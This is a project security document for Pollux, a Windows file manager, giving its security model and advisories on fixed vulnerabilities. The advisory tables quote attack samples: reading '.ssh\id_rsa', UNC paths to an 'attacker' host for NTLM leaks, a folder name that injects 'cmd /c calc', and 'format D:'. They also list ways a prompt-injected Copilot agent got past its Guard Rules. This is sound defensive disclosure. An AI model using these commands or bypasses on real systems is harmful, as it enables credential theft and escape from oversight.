# Security

## Reporting a vulnerability

Please report security issues privately, not as a public issue: use GitHub's *Report a vulnerability* (Security tab) or email the maintainer. Only the latest release is supported; fixes ship in the next release.

## Security model

| Area | What Pollux guarantees |
|---|---|
| **Network** | The Pollux process opens no network connections: no telemetry, no update check, no crash upload ([ADR 0001](docs/adr/0001-pollux-never-opens-network-connections.md)). No `HttpClient`/socket APIs are used. Exceptions run as separate processes the user starts or enables: `winget` (Updates view, automatic checks off by default), the Copilot CLI (off by default, [ADR 0005](docs/adr/0005-copilot-runs-out-of-process.md)) and network drives the user maps (SMB, with Windows' own credential prompt). |
| **Privileges** | Per-user install under `%LocalAppData%\Programs\Pollux` by default, manifest `asInvoker`, no admin rights needed. `install.ps1 -AllUsers` is an optional per-machine install to Program Files for setups where elevation is a real boundary ([ADR 0008](docs/adr/0008-optional-per-machine-install-for-the-admin-instance.md)). The optional Admin Instance asks through UAC/Delinea, runs without tray, hotkeys, keyboard hook, clipboard capture and Copilot, ignores command and terminal settings ([the full list](#settings-the-admin-instance-ignores)) and forwarded requests, starts tools found on PATH only from the system directory or Program Files and warns when it runs from a folder a normal user can write to. |
| **Starting tools** | Every external tool (git, winget, VS Code, terminals, `cmd`, PowerShell) is started by an absolute path found on the system PATH, never from the folder being browsed or Pollux's own folder. A missing tool gives a message instead. |
| **Trusted Folders** | git runs only inside Trusted Folders you marked (including subfolders; network locations cannot be trusted), and even there not for repos whose config defines filters, drivers, includes or command settings ([ADR 0006](docs/adr/0006-git-only-runs-in-trusted-folders.md)). Elsewhere the branch is read from `HEAD` without starting a process; `.git` files pointing to network paths are ignored. |
| **Releases** | Every release publishes `SHA256SUMS` and GitHub build provenance attestations for the zips; CI actions are pinned by commit SHA, only the upload job can write, NuGet restores are locked and the bundled Copilot CLI is checked against hashes recorded in this repo. Binaries are not code-signed. See *Verifying a release* below. |
| **System changes** | HKCU only: autostart (`Run` key, on by default), optional Win+E / Win+V takeover (low-level keyboard hook that only watches those two chords, records nothing). `uninstall.ps1` restores the Win+V setting and removes the `Run` key. |
| **Data at rest** | Settings, bookmarks, workspaces in `%AppData%\Pollux` (plain JSON, roams with the profile). Recent, session, logs, WebView2 profile, Copilot action log in `%LocalAppData%\Pollux` (plain text). Clipboard History (off by default) is DPAPI-encrypted for the current user, including images; clips marked private by the source app (password managers) are never recorded. Notes are plain `.md` in `Documents\Pollux\Notes`, which corporate OneDrive Known Folder Move may sync. |
| **Logs** | `errors.log` holds exception text (may contain paths). `trace.log` is opt-in (`trace.on`) and records paths and clipboard source process names, never clipboard content. Nothing is uploaded or rotated. |
| **Embedded web views** | WebView2 with DevTools, autofill and Edge background networking (sync, SmartScreen, Translate, component updates) off. Only the local virtual hosts are allowed; all other navigation and requests are blocked. Copilot panel and editor pages have a Content-Security-Policy; Markdown is escaped, never rendered as raw HTML. HTML/SVG previews run without scripts and serve only the previewed file, with no network, frame or download access; web messages are accepted only from Pollux's own pages. |
| **Preview handlers** | Quick Look and the Preview Pane show Office documents, mails, Visio drawings, fonts and other registered types with their Windows preview handler, like Explorer ([ADR 0009](docs/adr/0009-shell-preview-handlers.md)). That is third-party code (Microsoft Office, PDF readers, PowerToys, …): it runs only when you preview such a file, always out of process in Windows' `prevhost.exe` surrogate with your rights, never inside Pollux; handlers that insist on running in process are not used. The handler gets a read-only stream over the file. Files with a zone mark from the Internet or Restricted zone (downloads, mail attachments) are never handed to a handler, so Office never opens them outside Protected View; the Admin Instance never uses handlers. What a handler does with the document (Office's own previewers block external content and macros) is up to its vendor. Off with `preview.useShellHandlers`. |
| **Copilot** | Off by default; with it off no CLI process exists. Pollux never sees the GitHub token. Guard Rules ask before reading secrets, writing outside the Working Folder, network use, persistence, environment reads, nested shells and any shell statement they cannot analyse ([ADR 0007](docs/adr/0007-guard-rules-fail-closed-on-unanalysable-shell.md)); a Chat that read from an untrusted place (including network shares and cloud-synced folders) asks before everything but plain reads; prompts are refused while the sandbox or mode policy is unconfirmed; Plan mode and the sandbox are enforced per tool call. The CLI sends its own product telemetry to GitHub (governed by your Copilot plan / org policy). |
| **File operations** | Zip extraction rejects path traversal, never overwrites, refuses to write through links, asks before a zip bomb and keeps the Mark-of-the-Web; copies keep it too and keep EFS encryption. A mark that can't be read at that moment is carried as the Internet zone; a target that can't take one is reported. Recursive copy, size, compare, search and compress never follow links (junctions/symlinks, also to files); cloud placeholders are no links. Regexes have timeouts. Overwrites go through a temp file. |

### Settings the Admin Instance ignores

The Admin Instance reads the same `settings.json` as the normal Pollux, which any process running as the user can change. For these settings it uses a fixed value instead ([ADR 0008](docs/adr/0008-optional-per-machine-install-for-the-admin-instance.md); `SettingCatalog` in `Pollux.Core`, a test keeps this table and the code in step). What such a setting changes in Windows for the user (autostart, key takeovers, Windows' clipboard history, desktop icons) stays as the normal Pollux set it: the Admin Instance neither applies nor undoes it.

| Setting | Admin Instance uses | Why |
|---|---|---|
| `appearance.accentColor` | `#e5484d` | marks the Admin Instance |
| `app.resident` | off | no tray; it ends with its last window |
| `app.startWithWindows` | off | autostart belongs to the normal Pollux |
| `app.takeOverWinE` | off | no keyboard hook |
| `app.globalHotkey` | off | no global hotkeys |
| `terminal.app` | default `wt` | S-09 |
| `terminal.windowsTerminalProfile` | default | S-09: a profile's command line is any program |
| `terminal.fallbackShell` | default `pwsh` | S-09 |
| `integration.vsCodeCommand` | default `code` | S-09 |
| `integration.copilotAppCommand` | off | S-09: the Copilot app has no fixed command, so it is not started |
| `notes.globalHotkey` | off | no global hotkeys |
| `downloads.globalHotkey` | off | no global hotkeys |
| `updates.checkAutomatically` | off | no scheduled winget check |
| `preview.useShellHandlers` | off | the handler surrogate would run third-party code elevated |
| `inbox.hideDesktopIcons` | off | the desktop belongs to the normal Pollux |
| `copilot.enabled` | off | Copilot never runs elevated ([ADR 0005](docs/adr/0005-copilot-runs-out-of-process.md)) |
| `clipboard.enabled` | off | no clipboard capture |
| `clipboard.globalHotkey` | off | no global hotkeys |
| `clipboard.takeOverWinV` | off | no keyboard hook |
| `snap.enabled` | off | no Snap |
| `snap.globalHotkey` | off | no global hotkeys |
| `snap.takeOverWinShiftS` | off | no keyboard hook |
| `snap.takeOverPrintKey` | off | no keyboard hook |

Every other setting applies in the Admin Instance as in the normal Pollux. Its Settings window marks the ignored ones.

## Security review 2026-10-11

Manual code review of commit `9f7a9b1` (all of `src/`, install scripts, CI workflows, dependencies) across four areas: process execution & OS integration, WebView2, Copilot guard rules, file operations / data / supply chain.

Automated checks:

- `dotnet list package --vulnerable --include-transitive`: no known vulnerable packages (Pollux.Core, Pollux.Copilot; Pollux.App needs a Windows host).
- Secret scan of tracked files and full git history: nothing found.
- Network API scan of `src/`: no network calls in Pollux's own code.
- Vendored JS: Monaco 0.57.0, xterm.js 6.0.0, jsQR 1.4.0 (Snap Board QR codes), no known CVEs.

### Findings

Status: every finding is fixed in v1.5 unless the Status column says otherwise. Findings are listed as reported, at commit `9f7a9b1`.

| ID | Severity | Status | Finding | Where |
|---|---|---|---|---|
| S-01 | High | fixed (v1.5) | **Browsing a folder can run code from an untrusted git repo.** The git status badge runs `git status` automatically; a repo's own `.git/config` + `.gitattributes` can define a `clean` filter that git executes. `fsmonitor` and hooks are already disabled, filters are not. | `Services/GitInfo.cs:25` |
| S-02 | High | fixed (v1.5) | **Binary planting via "Open in VS Code".** Runs `cmd /c code …` with the browsed folder as working directory; a `code.cmd`/`code.bat` in that folder runs instead of VS Code. Same for "Open in Copilot app". | `Services/Shell.cs:74-84` |
| S-03 | High | fixed (v1.5) | **Copilot can read protected secrets through PowerShell expressions** like `Get-Content (Join-Path $HOME '.ssh\id_rsa')`, string concatenation or `[IO.File]::ReadAllText(...)`; the shell parser treats them as harmless. Silent in Allow All / Assisted. | `Core/Copilot/Guards/ShellCommand.cs:349`, `GuardRules.cs:143` |
| S-04 | High | fixed (v1.5) | **Device / admin-share paths bypass protected locations and taint**: `\\?\C:\…`, `\\.\C:\…`, `\\localhost\C$\…`. | `Core/Copilot/Guards/ProtectedPaths.cs:73`, `FolderFiles.cs:104` |
| S-05 | Medium | fixed (v1.5) | **NTLM hash leak by browsing**: a `.git` *file* with `gitdir: \\attacker\x` makes Pollux access that UNC path (SMB authentication). | `Services/GitInfo.cs:66-77` |
| S-06 | Medium | fixed (v1.5) | **NTLM hash leak via Copilot**: `pollux_navigate` skips approval and accepts UNC paths, so a prompt-injected chat can make the Pollux process contact any host. | `Copilot/Tools/PolluxTools.cs:56`, `Chat/GuardRequests.cs:121` |
| S-07 | Medium | fixed (v1.5) | **HTML/SVG preview runs scripts without CSP** and maps the file's whole folder, so a malicious `.html` can read its sibling files. Exfiltration paths not covered by the request filter: WebSocket, WebRTC, iframe requests. No privileged bridge is reachable. | `Views/PreviewController.cs:17,133`, `Services/WebHost.cs:61` |
| S-08 | Medium | fixed (v1.5) | **Terminal binary planting**: "Open terminal here" starts `wt.exe` / `pwsh.exe` / `powershell.exe` by bare name with the browsed folder as working directory. (To verify on Windows.) | `Services/Shell.cs:49-71` |
| S-09 | Medium | fixed (v1.5) | **Admin Instance uses user-writable settings and binaries**: command settings (`vsCodeCommand`, `copilotAppCommand`, terminal profile) go unescaped into `cmd /c` in the elevated process; the exe lives in user-writable `%LocalAppData%`. Matters where elevation is a real boundary (standard user + Delinea). | `Services/ExtraFeatures.cs:135`, `Shell.cs:51,75` |
| S-10 | Medium | fixed (v1.5) | **Mark-of-the-Web is lost**: the built-in copy engine copies only the main data stream (drops `Zone.Identifier` and EFS), and zip extraction does not propagate MOTW. Downloaded files lose SmartScreen / Office Protected View. | `Core/Operations/TransferRunner.cs:317`, `Core/Archives/ZipArchiver.cs:209` |
| S-11 | Medium | fixed (v1.5) | **Copilot Guard Rules are denylists with gaps**: DNS exfiltration (`nslookup`, `Resolve-DnsName`), .NET network types, pipelines into `Remove-Item` outside the Working Folder, persistence (`setx`, `git config --global`) are allowed. | `Core/Copilot/Guards/GuardRules.cs` |
| S-12 | Medium | fixed (v1.5) | **Tainted Chat is too narrow**: network shares, OneDrive/SharePoint and cloned repos don't taint; junctions into Downloads aren't resolved; tools without a path argument stay unrestricted. | `Core/Origins/Origin.cs` (`Place`), `Core/Copilot/Guards/GuardRules.cs` (`Taint`) |
| S-13 | Medium | fixed (v1.5) | **Missing protected credential stores**: `%AppData%\GitHub CLI\hosts.yml`, `.git-credentials`, `.npmrc`, `.docker\config.json`, `.kube\config`, `NuGet.Config`, `*.kdbx`. | `Core/Copilot/Guards/ProtectedPaths.cs` |
| S-14 | Medium | fixed (v1.5) | **Windows Terminal `;` separator**: a folder named `x; cmd /c calc` may start an extra command via `wt.exe -d`. (To verify on Windows.) | `Services/Shell.cs:50` |
| S-15 | Low | fixed (v1.5) | Helpers `git`, `winget`, `cmd.exe`, `powershell.exe` started by bare name (search order includes Pollux's own folder and current directory). | `GitInfo.cs:25`, `UpdatesWindow.cs:235,282`, `LinkTools.cs:80` |
| S-16 | Low | fixed (v1.5) | WebView2: no `DownloadStarting` handler; script dialogs and default context menus enabled; web-message handlers don't check `e.Source` or ranges (terminal input bridge). | `Services/WebHost.cs:45`, `Views/TerminalController.cs:47` |
| S-17 | Low | fixed (v1.5), except the environment: the CLI still receives your full environment (out of scope, see ADR 0005); Pollux now fails closed and Guard Rules ask before environment reads | Copilot: ADS suffix (`secret.key::$DATA`) bypasses `*.key`/`*.pfx` patterns; full environment (incl. tokens like `GH_TOKEN`) is passed to the CLI; sandbox / mode-policy failures fail open. | `Guards/ProtectedPaths.cs`, `Connection/CopilotCliEnvironment.cs`, `Chat/CopilotChat.cs:278,745` |
| S-18 | Low | fixed (v1.5), except code signing: binaries stay unsigned, verify with checksums and attestations (Authenticode planned later) | Supply chain: release binaries unsigned, no checksums or provenance; actions pinned by tag, `contents: write` at workflow level; Copilot CLI hash comes from the same release as the download; no NuGet lock file. | `.github/workflows/release.yml`, `Directory.Packages.props` |
| S-19 | Low | fixed (v1.5) | No size / ratio limit on zip extraction (zip bomb); "Extract here" writes through an existing junction in the target folder. | `Core/Archives/ZipArchiver.cs:185,205` |
| S-20 | Info | partly fixed (v1.5): the `cd /d` `%VAR%` expansion is fixed; plain-text Copilot chat list/action log and CurrentUser DPAPI scope are by design (out of scope) | Copilot chat list and action log (`%LocalAppData%\Pollux\copilot`) are plain text; DPAPI for the clipboard uses CurrentUser scope (no protection against malware running as you); `cd /d "…"` in the embedded cmd expands `%VAR%`. | — |

## Security review 2026-10-25

Source-only pass with the open-source [security-audit-skill](https://github.com/cloudflare/security-audit-skill) (quick profile, commit `63bc2db`): reconnaissance, six hunter units (single-instance forwarding, WebView2 policy and panel messages, Copilot Guard Rules, zip extraction, git gate, process launching), one fresh verifier per candidate. No target code was run, so nothing is "confirmed" by the audit itself; three leads were then reproduced with failing unit tests and fixed. This is a partial pass, not a claim that the rest is clean. A follow-up code review (S-24 to S-32) covered shell preview handlers, drag and drop and transfers, the path bar, the Snap/Notes/Clipboard stores, CI and installer scripts, Settings and Trusted Folder seeding and tool approvals; the Mac cannot run the Windows-only parts, and panel focus and the link tooltip were checked in the Windows VM.

| ID | Severity | Status | Finding | Where |
|---|---|---|---|---|
| S-21 | Medium | fixed (v1.8) | **Glued redirect bypassed the Guard Rules**: `echo x>C:\path` (no space) was one token, so the write target was never checked; it was allowed outside the Working Folder and into `%AppData%\Pollux\settings.json` (Trusted Folders, Guard Rule extensions, `copilot.cliPath`). Redirects are now taken out of the words of a command wherever they stand, so chained redirects and one next to the command word are checked too. | `Core/Copilot/Guards/ShellCommand.cs` (`Split`), `GuardRules.cs` (`WriteTargets`) |
| S-22 | Low | fixed (v1.8) | **Allow for this Chat covered every tool without a path**: requests of kind Other shared one key. | `Copilot/Chat/ToolApprovals.cs` (`Key`) |
| S-23 | Low | fixed (v1.8) | **Zip extraction accepted `:` in entry names** (NTFS alternate data streams); only the browse path refused them. | `Core/Archives/ZipArchiver.cs` (`ExtractCore`) |
| S-24 | Medium | fixed (v1.8) | **Path-bar autocomplete contacted UNC hosts while typing**: pasting `\\attacker\s\x` listed that share over SMB (NTLM authentication) before Enter, against ADR 0010. UNC paths now complete only on the server the Tab is already on. | `Core/Navigation/PathCompletion.cs` (`ResolveDirectory`) |
| S-25 | Low | fixed (v1.8) | **Unreadable zone stream counted as "no mark"**: if an indexer or download held `Zone.Identifier` open, a downloaded file could go to a shell preview handler, and a copy or an extracted file lost its Mark-of-the-Web silently. Unreadable now blocks the handler, and copies and extracted files get the Internet zone instead. | `Core/Origins/Origin.cs` (`Of`, `CarryMark`), `Core/Origins/WindowsMachine.cs` (`ReadZone`) |
| S-26 | Low | fixed (v1.8) | **Note titles that are Windows device names** (`CON`, `NUL`, …) became file names; the note was lost or saving failed. The timestamp name is used instead. | `Core/Notes/NoteText.cs` (`FileName`) |
| S-27 | Info | fixed (v1.8) | Forgejo CI checkouts kept the job token in `.git/config` while running PR code; `persist-credentials: false` now. | `.forgejo/workflows/test.yml` |
| S-28 | Low | fixed (v1.8) | **Shell preview handlers got files from network locations**, which carry no zone stream (NTLM via links in Office files). Files on UNC paths and network or unknown drives now get Pollux's own preview. | `Core/Origins/Origin.cs` (`Of`), `Core/Files/PreviewPolicy.cs` (`AllowsShellHandler`) |
| S-29 | Low | fixed (v1.8) | **Copy and move followed file symlinks and a top-level link folder**: a `notes.txt` linking to `..\..\.ssh\id_rsa` copied the key, and a move to another volume copied and deleted the files inside a junction's target. Links (file or folder, top level too) are now skipped with an error; a same-volume move renames the link itself. This covers Pollux's own engine (the default); with `files.operationEngine: windows` the Windows shell copies. OneDrive placeholders are not links and are copied. | `Core/Operations/TransferRunner.cs` (`Plan`) |
| S-30 | Low | fixed (v1.8) | **Smaller audit findings**: a failed Mark-of-the-Web write on copy or extract was silent (now reported); Trusted Folder seeding did not resolve links, a redirected Downloads folder or cloud-synced folders (links resolved, every Untrusted Place excluded, as Tainted Chat sees them); the Notes list followed junctions (links are skipped, OneDrive placeholders stay); Copilot approval ids restarted per Chat (random per-instance prefix); zone parsing ignored INI sections (`ZoneId` only counts in `[ZoneTransfer]`). | `Origins/Origin.cs`, `TransferRunner.cs`, `ZipArchiver.cs`, `TrustedFolderSeeding.cs`, `Notes/NoteFiles.cs`, `ToolApprovals.cs` |
| S-31 | Low | fixed (v1.8) | **Elevated winget ran the `winget` found on PATH as administrator**, including the user-writable `WindowsApps` alias that any process of the user can replace. The elevated script now resolves winget.exe of the installed App Installer package itself (`Get-AppxPackage`, under `Program Files\WindowsApps`, writable only by administrators) and never names the PATH hit. | `Core/Launch/LaunchPlanner.cs` (`ElevatedWinget`) |
| S-32 | Low | fixed (v1.8) | **A Link inside a Trusted Folder let git run where it points**: a junction or symbolic link in a Trusted Folder that leads into Downloads ran `git status` on the repository there (its config filters included). Trusted Folders are now matched by where Links really point; a folder whose links cannot be resolved is not trusted, and Trusted Folder seeding no longer seeds when an excluded folder's links cannot be resolved. | `Core/Git/GitGate.cs` (`IsTrusted`), `TrustedFolderSeeding.cs`, `Core/Files/Links.Disk.cs` |
| S-33 | Medium | fixed (v1.8.1) | **The Guard Rules did not see commands a shell gets as input or through another command**: `bash <<< "sudo ls"`, `echo "sudo ls" \| bash`, `powershell "format D:"`, `eval`, `xargs` and `wsl -d Ubuntu sudo ls` were allowed. Text visible in the command line is now judged like a command written out; a shell or interpreter without a script or visible code asks, and so does `xargs`, which adds arguments. | `Core/Copilot/Guards/NestedCode.cs` |
| S-34 | Medium | fixed (v1.8.2) | **Programs that git starts got past the Guard Rules**: `git -c alias.x='!sudo ls' x` and `git -c core.pager=…` were allowed although git runs the value, and `-C` after `git -c a=b` was missed; `git config`, `rebase --exec`, `submodule foreach`, `bisect run`, `archive --exec`, `init --template`, `grep -O` and variables such as `GIT_PAGER` or `HOME` had the same effect. Such a program is now judged like a command written out and asks, unless the setting is known to be harmless (`color.*`, `user.name`, …). A download piped into `python3.12`, `tcsh`, `deno` and other interpreters is blocked like one piped into `sh`. | `Core/Copilot/Guards/GitOptions.cs`, `ProgramVariables.cs`, `NestedCode.cs` |
| S-35 | Medium | fixed (v1.8.2) | **git's settings and hooks could be written as plain files**: `cp foo .git/config` and `echo … > .git/hooks/pre-commit` were allowed inside the Working Folder, although git starts the programs they name. A shell command that names a path in a `.git` folder now asks unless it is known to only read, and so does a file tool that writes there, also through a link; messages, lock files and `info/exclude` stay allowed. | `Core/Copilot/Guards/GitFolder.cs`, `GuardRules.GitFolder.cs` |
| S-36 | Medium | fixed (v1.8.2) | **Protected secrets could be named in a spelling only some shells read**: `cat .en\v` reads `.env` in bash, but was judged as a file `v` in a folder `.en`. Dropped backslashes and empty parameters, brace expansion, character sets, `~name`, `/c/…`, PowerShell lists and provider paths are now judged in those readings as well; `cat .\env`, which is `.env` in bash only, asks. | `Core/Copilot/Guards/PathSpellings.cs`, `GuardRules.cs` |
| S-37 | Medium | fixed (v1.8.3) | **Some less common forms of commands got past the Guard Rules**: write targets written into a short option, interpreters with a version in their name or rarely used ones, a changed search path for programs, variables that load code, copying or moving a folder that is itself a repository, and Untrusted Places in a spelling only some shells read. The forms found are now judged like the usual ones. | `Core/Copilot/Guards/GuardRules.cs`, `GuardRules.GitFolder.cs`, `NestedCode.cs`, `Interpreter.cs`, `ProgramVariables.cs`, `ShellCommand.cs`, `FolderFiles.cs` |

## Verifying a release

Each release contains `SHA256SUMS` and a build provenance attestation per zip.

```powershell
# Checksum (compare with the line for your zip in SHA256SUMS)
(Get-FileHash .\Pollux-win-x64.zip -Algorithm SHA256).Hash
# Provenance: proves the zip was built by this repository's release workflow (GitHub CLI)
gh attestation verify .\Pollux-win-x64.zip --repo <owner>/<repo>
```

Release builds are not code-signed, so AppLocker/WDAC/Smart App Control may still block them; check with IT.

## Recommendations for a corporate laptop

1. Mark only folders you trust as Trusted Folders (Settings, `files.trustedFolders`); never your Downloads or a share.
2. Where the Admin Instance matters (standard user + Delinea), use `install.ps1 -AllUsers` and verify the release first.
3. `install.ps1` is run with `-ExecutionPolicy Bypass`; use `Unblock-File` if policy forbids it.
4. Keep in mind that the Copilot CLI sees your environment variables, that notes may sync to OneDrive and that `%AppData%\Pollux` roams.
